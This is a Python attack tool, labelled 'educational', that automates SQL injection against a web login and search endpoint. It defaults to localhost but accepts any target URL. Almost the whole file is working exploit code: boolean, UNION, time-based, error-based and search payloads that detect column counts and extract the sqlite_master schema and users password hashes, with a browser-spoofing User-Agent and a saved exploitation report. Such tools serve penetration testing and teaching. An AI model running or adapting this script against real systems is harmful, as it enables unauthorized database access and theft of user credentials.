#!/usr/bin/env python3
"""
Advanced SQL Injection Attacks - Testing Script
Educational purposes only
"""

import requests
import time
import json
import sqlite3
import string
import hashlib
from urllib.parse import quote, unquote
from concurrent.futures import ThreadPoolExecutor, as_completed
import sys

class AdvancedSQLiAttacker:
    def __init__(self, base_url="http://localhost:5000"):
        self.base_url = base_url
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        
    def test_boolean_based(self):
        """Boolean-Based Blind SQL Injection Testing"""
        print("\n[+] Testing Boolean-Based Blind SQL Injection")
        
        payloads = [
            "' OR '1'='1",
            "' AND '1'='1",
            "' AND 1=1 --",
            "' AND 1=2 --",
            "' OR EXISTS(SELECT 1 FROM users WHERE username='admin') --",
        ]
        
        results = []
        for payload in payloads:
            data = {
                'username': payload,
                'password': 'test'
            }
            
            start_time = time.time()
            try:
                response = self.session.post(
                    f"{self.base_url}/vulnerable_login",
                    data=data,
                    timeout=10
                )
                exec_time = time.time() - start_time
                
                success = "Login successful" in response.text
                results.append({
                    'payload': payload,
                    'success': success,
                    'time': f"{exec_time:.2f}s",
                    'length': len(response.text)
                })
                
                if success:
                    print(f"  [+] Boolean-based injection successful: {payload}")
                    
            except Exception as e:
                print(f"  [-] Error: {e}")
            
            time.sleep(0.5)
        
        return results
    
    def test_union_based(self):
        """Union-Based SQL Injection Testing"""
        print("\n[+] Testing Union-Based SQL Injection")
        
        # Detect column count
        print("  [*] Detecting column count...")
        column_count = None
        
        for i in range(1, 10):
            payload = f"' ORDER BY {i} --"
            data = {'username': payload, 'password': 'test'}
            
            try:
                response = self.session.post(
                    f"{self.base_url}/vulnerable_login",
                    data=data,
                    timeout=10
                )
                
                if "syntax error" in response.text.lower() or "ORDER BY" in response.text:
                    column_count = i - 1
                    print(f"  [+] Column count: {column_count}")
                    break
            except Exception as e:
                print(f"  [-] Error: {e}")
        
        if column_count:
            # Test Union attack
            columns = ",".join([str(i) for i in range(1, column_count + 1)])
            payload = f"' UNION SELECT {columns} FROM users --"
            
            data = {'username': payload, 'password': 'test'}
            try:
                response = self.session.post(
                    f"{self.base_url}/vulnerable_login",
                    data=data,
                    timeout=10
                )
                
                if "Login successful" in response.text:
                    print(f"  [+] Union attack successful!")
                    return True, column_count
            except Exception as e:
                print(f"  [-] Error: {e}")
        
        return False, None
    
    def test_time_based(self):
        """Time-Based Blind SQL Injection Testing"""
        print("\n[+] Testing Time-Based Blind SQL Injection")
        
        payloads = [
            ("' AND (SELECT randomblob(1000000000)) --", 2),
            ("' OR (SELECT randomblob(1000000000)) --", 2),
            (f"' AND (SELECT sqlite_version()) AND randomblob(1000000000) --", 2),
        ]
        
        for payload, expected_delay in payloads:
            print(f"  [*] Testing payload: {payload[:50]}...")
            
            start_time = time.time()
            data = {'username': payload, 'password': 'test'}
            try:
                response = self.session.post(
                    f"{self.base_url}/vulnerable_login",
                    data=data,
                    timeout=10
                )
                actual_delay = time.time() - start_time
                
                if actual_delay >= expected_delay:
                    print(f"  [+] Time-based injection possible (delay: {actual_delay:.1f}s)")
                    return True, payload
                else:
                    print(f"  [-] No significant delay ({actual_delay:.1f}s)")
            except Exception as e:
                print(f"  [-] Error: {e}")
        
        return False, None
    
    def test_error_based(self):
        """Error-Based SQL Injection Testing"""
        print("\n[+] Testing Error-Based SQL Injection")
        
        payloads = [
            "' AND 1=CAST((SELECT sqlite_version()) AS INTEGER) --",
            "' OR 1=CAST((SELECT sqlite_version()) AS INTEGER) --",
        ]
        
        for payload in payloads:
            print(f"  [*] Testing payload: {payload[:50]}...")
            
            data = {'username': payload, 'password': 'test'}
            try:
                response = self.session.post(
                    f"{self.base_url}/vulnerable_login",
                    data=data,
                    timeout=10
                )
                
                if "error" in response.text.lower() or "syntax" in response.text.lower():
                    print(f"  [+] Error-based injection successful!")
                    print(f"  [+] Error: {response.text[:200]}")
                    return True, payload
            except Exception as e:
                print(f"  [-] Error: {e}")
        
        return False, None
    
    def test_search_injection(self):
        """Test injection in search functionality"""
        print("\n[+] Testing Search Function SQL Injection")
        
        payloads = [
            "' UNION SELECT name, sql, NULL, NULL FROM sqlite_master --",
            "' UNION SELECT username, password_hash, NULL, NULL FROM users --",
            "test' UNION SELECT 1,2,3,4 --",
        ]
        
        for payload in payloads:
            print(f"  [*] Testing payload: {payload[:50]}...")
            
            try:
                response = self.session.get(
                    f"{self.base_url}/vulnerable_search",
                    params={'q': payload},
                    timeout=10
                )
                
                if response.status_code == 200:
                    print(f"  [+] Search injection successful with payload: {payload[:30]}...")
                    # Check if we got database information
                    if 'sqlite_master' in response.text or 'users' in response.text:
                        print(f"  [!] Database information leaked!")
            except Exception as e:
                print(f"  [-] Error: {e}")
    
    def automated_exploitation(self):
        """Automated exploitation pipeline"""
        print("\n" + "="*60)
        print("[*] STARTING AUTOMATED EXPLOITATION")
        print("="*60)
        
        results = {}
        
        # Test all techniques
        techniques = [
            ("Boolean-Based", self.test_boolean_based),
            ("Union-Based", self.test_union_based),
            ("Time-Based", self.test_time_based),
            ("Error-Based", self.test_error_based),
            ("Search Injection", self.test_search_injection),
        ]
        
        for name, func in techniques:
            print(f"\n[*] Testing {name}...")
            try:
                if name == "Boolean-Based":
                    result = func()
                    results[name] = result
                elif name == "Union-Based":
                    success, columns = func()
                    results[name] = {"success": success, "columns": columns}
                elif name in ["Time-Based", "Error-Based"]:
                    success, payload = func()
                    results[name] = {"success": success, "payload": payload}
                else:
                    func()
            except Exception as e:
                print(f"  [-] Error in {name}: {e}")
                results[name] = {"error": str(e)}
        
        # Generate report
        self.generate_report(results)
        
        return results
    
    def generate_report(self, results):
        """Generate exploitation report"""
        print("\n" + "="*60)
        print("[*] EXPLOITATION REPORT")
        print("="*60)
        
        vulnerabilities = []
        
        for technique, result in results.items():
            if isinstance(result, dict):
                if result.get('success'):
                    print(f"[+] {technique}: VULNERABLE")
                    vulnerabilities.append(technique)
                elif 'error' in result:
                    print(f"[-] {technique}: ERROR - {result['error']}")
                else:
                    print(f"[-] {technique}: NOT VULNERABLE")
            elif isinstance(result, list):
                vulnerable = any(r.get('success') for r in result)
                if vulnerable:
                    print(f"[+] {technique}: VULNERABLE")
                    vulnerabilities.append(technique)
                else:
                    print(f"[-] {technique}: NOT VULNERABLE")
        
        if vulnerabilities:
            print(f"\n[!] FOUND {len(vulnerabilities)} VULNERABILITIES:")
            for vuln in vulnerabilities:
                print(f"    • {vuln}")
        else:
            print("\n[+] No vulnerabilities found")
        
        # Save report to file
        report = {
            'target': self.base_url,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
            'vulnerabilities': vulnerabilities,
            'detailed_results': results
        }
        
        import os
        os.makedirs('reports', exist_ok=True)
        
        filename = f"reports/exploitation_report_{int(time.time())}.json"
        with open(filename, 'w') as f:
            json.dump(report, f, indent=2)
        
        print(f"\n[+] Report saved to: {filename}")

def main():
    if len(sys.argv) > 1:
        target_url = sys.argv[1]
    else:
        target_url = "http://localhost:5000"
    
    print("[*] Advanced SQL Injection Attack Tool")
    print("[*] For educational purposes only")
    print(f"[*] Target: {target_url}")
    
    attacker = AdvancedSQLiAttacker(target_url)
    attacker.automated_exploitation()

if __name__ == "__main__":
    main()